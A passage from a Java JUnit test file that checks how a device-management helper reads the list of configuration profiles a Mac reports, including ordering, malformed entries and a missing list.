    /** An acknowledged ProfileList answer with the given list. */
    private static String profileListAnswer(NSArray profiles) {
        NSDictionary message = new NSDictionary();
        message.put("Status", "Acknowledged");
        message.put("CommandUUID", UUID.randomUUID().toString());
        message.put("UDID", "UDID-OF-THE-TEST-MAC");
        message.put("ProfileList", profiles);
        return message.toXMLPropertyList();
    }

    @Nested
    @DisplayName("Reading the profiles a Mac lists")
    class ReadProfileList {

        @Test
        @DisplayName("Each listed profile gives its PayloadIdentifier, in the Mac's order")
        void listedProfiles_returnsIdentifiersInOrder() {
            // Arrange: the Mac lists two profiles.
            String answer = profileListAnswer(new NSArray(listedProfile("com.example.passcode"),
                    listedProfile("com.example.firewall")));

            // Act: the answer is read.
            List<String> profileIdentifiers = helper.readProfileList(answer);

            // Assert: both identifiers come back in the listed order.
            assertEquals(List.of("com.example.passcode", "com.example.firewall"), profileIdentifiers);
        }

        @Test
        @DisplayName("An entry without an identifier, with a blank one, or that is not a dictionary is left out")
        void malformedEntry_isLeftOut() {
            // Arrange: only the last of four entries names a profile.
            String answer = profileListAnswer(new NSArray(listedProfile(null), listedProfile(" "),
                    new NSString("not-a-profile"), listedProfile("com.example.firewall")));

            // Act: the answer is read.
            List<String> profileIdentifiers = helper.readProfileList(answer);

            // Assert: only the well-formed entry is kept.
            assertEquals(List.of("com.example.firewall"), profileIdentifiers);
        }

        @Test
        @DisplayName("An answer without a list gives no profiles")
        void noList_returnsEmpty() {
            // Arrange: an acknowledged answer that carries no ProfileList.
            String answer = acknowledgedAnswer("Other", new NSDictionary());

            // Act: the answer is read.
            List<String> profileIdentifiers = helper.readProfileList(answer);

            // Assert: the Mac reads as listing nothing.
            assertTrue(profileIdentifiers.isEmpty());
        }
    }
}
